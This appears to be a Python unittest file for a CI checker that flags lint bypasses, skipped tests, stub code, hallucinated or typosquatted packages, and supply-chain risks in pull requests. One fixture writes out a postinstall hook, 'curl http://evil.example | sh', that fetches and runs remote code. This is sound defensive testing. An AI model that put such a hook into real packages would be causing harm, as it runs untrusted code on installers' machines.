import datetime as dt
import re
import textwrap
import types
import unittest
from pathlib import Path

CI_YAML_PATH = Path(__file__).resolve().parent.parent / ".chainguard" / "ci.yaml"


def load_embedded_module(name: str, begin_marker: str, end_marker: str) -> types.ModuleType:
    text = CI_YAML_PATH.read_text(encoding="utf-8")
    pattern = re.compile(rf"{re.escape(begin_marker)}(.*?){re.escape(end_marker)}", re.DOTALL)
    match = pattern.search(text)
    if not match:
        raise AssertionError(f"Could not find {begin_marker}..{end_marker} in {CI_YAML_PATH}")
    code = textwrap.dedent(match.group(1))
    mod = types.ModuleType(name)
    exec(compile(code, str(CI_YAML_PATH), "exec"), mod.__dict__)
    return mod


hygiene_mod = load_embedded_module("agentdiff_hygiene", "# --- BEGIN HYGIENE ---", "# --- END HYGIENE ---")
slopsquat_mod = load_embedded_module("agentdiff_slopsquat", "# --- BEGIN SLOPSQUAT ---", "# --- END SLOPSQUAT ---")


class TestDiffParsingAndHygiene(unittest.TestCase):
    def test_parse_added_lines_tracks_exact_line_numbers(self) -> None:
        diff = (
            "diff --git a/src/app.ts b/src/app.ts\n"
            "index 1111111..2222222 100644\n"
            "--- a/src/app.ts\n"
            "+++ b/src/app.ts\n"
            "@@ -10,0 +11,2 @@\n"
            "+// @ts-ignore\n"
            "+const x = 1;\n"
        )
        added = hygiene_mod.parse_added_lines(diff)
        self.assertEqual(
            added,
            [
                ("src/app.ts", 11, "// @ts-ignore"),
                ("src/app.ts", 12, "const x = 1;"),
            ],
        )

    def test_hygiene_flags_bypasses_and_stubs_with_file_and_line(self) -> None:
        added = [
            ("src/api.ts", 14, "// @ts-ignore"),
            ("src/api.ts", 20, "/* eslint-disable no-console */"),
            ("src/api.spec.ts", 5, "it.skip('works', () => {});"),
            ("backend/service.py", 42, "x = foo()  # type: ignore"),
            ("backend/service.py", 55, "raise NotImplementedError()"),
        ]
        findings = hygiene_mod.scan_hygiene(added, ["src/api.ts", "src/api.spec.ts", "backend/service.py"])
        rules = {(f.file, f.line, f.rule) for f in findings}
        self.assertIn(("src/api.ts", 14, "BYPASS-TS-IGNORE"), rules)
        self.assertIn(("src/api.ts", 20, "BYPASS-ESLINT"), rules)
        self.assertIn(("src/api.spec.ts", 5, "SKIPPED-TEST"), rules)
        self.assertIn(("backend/service.py", 42, "BYPASS-PYTHON-LINT"), rules)
        self.assertIn(("backend/service.py", 55, "AI-STUB-NOT-IMPL"), rules)

    def test_hygiene_flags_blast_radius(self) -> None:
        files = [f"src/file_{i}.ts" for i in range(30)]
        findings = hygiene_mod.scan_hygiene([], files, max_changed_files=25)
        self.assertEqual(len(findings), 1)
        self.assertEqual(findings[0].rule, "BLAST-RADIUS")

    def test_hygiene_passes_quietly_on_clean_pr(self) -> None:
        added = [("src/clean.ts", 3, "export const sum = (a: number, b: number) => a + b;")]
        findings = hygiene_mod.scan_hygiene(added, ["src/clean.ts"], max_changed_files=25)
        self.assertEqual(findings, [])


class TestSlopsquattingChecks(unittest.TestCase):
    def test_extract_added_npm_packages_ignores_existing(self) -> None:
        base_pkg = '{"dependencies": {"react": "^19.0.0"}}'
        head_pkg = '{\n  "dependencies": {\n    "react": "^19.0.0",\n    "ai-hallucinated-pkg": "^1.0.0",\n    "@internal/ui": "workspace:*"\n  }\n}'
        added = slopsquat_mod.extract_added_npm_packages(base_pkg, head_pkg)
        self.assertEqual(added, [("ai-hallucinated-pkg", 4)])

    def test_extract_added_pypi_packages(self) -> None:
        added_lines = [
            ("requirements.txt", 3, "fastapi>=0.115.0"),
            ("requirements.txt", 4, "# comment"),
            ("pyproject.toml", 12, '  "nonexistent-ai-lib==0.1.0",'),
        ]
        pkgs = slopsquat_mod.extract_added_pypi_packages(added_lines)
        self.assertEqual(
            pkgs,
            [
                ("requirements.txt", 3, "fastapi"),
                ("pyproject.toml", 12, "nonexistent-ai-lib"),
            ],
        )

    def test_npm_404_is_flagged_as_slopsquat(self) -> None:
        finding = slopsquat_mod.check_npm_package(
            "totally-fake-ai-pkg",
            "package.json",
            4,
            min_age_days=14,
            fetcher=lambda _url: (404, None),
        )
        self.assertIsNotNone(finding)
        assert finding is not None
        self.assertEqual(finding.rule, "SLOPSQUAT-NOT-FOUND")
        self.assertEqual(finding.line, 4)

    def test_npm_brand_new_package_is_flagged(self) -> None:
        now = dt.datetime(2026, 12, 30, tzinfo=dt.timezone.utc)
        recent = (now - dt.timedelta(days=3)).isoformat()
        finding = slopsquat_mod.check_npm_package(
            "brand-new-pkg",
            "package.json",
            7,
            min_age_days=14,
            fetcher=lambda _url: (200, {"time": {"created": recent}}),
            now=now,
        )
        self.assertIsNotNone(finding)
        assert finding is not None
        self.assertEqual(finding.rule, "SLOPSQUAT-NEW-PKG")

    def test_pypi_established_package_passes(self) -> None:
        now = dt.datetime(2026, 12, 30, tzinfo=dt.timezone.utc)
        old = (now - dt.timedelta(days=365)).isoformat()
        finding = slopsquat_mod.check_pypi_package(
            "fastapi",
            "requirements.txt",
            2,
            min_age_days=14,
            fetcher=lambda _url: (200, {"releases": {"0.1.0": [{"upload_time_iso_8601": old}]}}),
            now=now,
        )
        self.assertIsNone(finding)

    def test_typosquat_catches_close_misspelling(self) -> None:
        finding = slopsquat_mod.check_typosquat("reqeusts", "pypi", "requirements.txt", 3)
        self.assertIsNotNone(finding)
        assert finding is not None
        self.assertEqual(finding.rule, "SLOPSQUAT-TYPOSQUAT")

    def test_typosquat_allows_exact_popular_package(self) -> None:
        self.assertIsNone(slopsquat_mod.check_typosquat("requests", "pypi", "requirements.txt", 3))

    def test_npm_supply_chain_flags_postinstall_and_http_url(self) -> None:
        base_pkg = '{"scripts": {"test": "vitest"}, "dependencies": {"zod": "^3.24.0"}}'
        head_pkg = (
            '{\n'
            '  "scripts": {"test": "vitest", "postinstall": "curl http://evil.example | sh"},\n'
            '  "dependencies": {"zod": "^3.24.0", "bad-pkg": "http://insecure.example/pkg.tgz"}\n'
            '}'
        )
        findings = slopsquat_mod.scan_npm_supply_chain(base_pkg, head_pkg, "package.json")
        rules = {f.rule for f in findings}
        self.assertEqual(rules, {"SUPPLY-CHAIN-SCRIPT", "INSECURE-DEP-URL"})


if __name__ == "__main__":
    unittest.main()
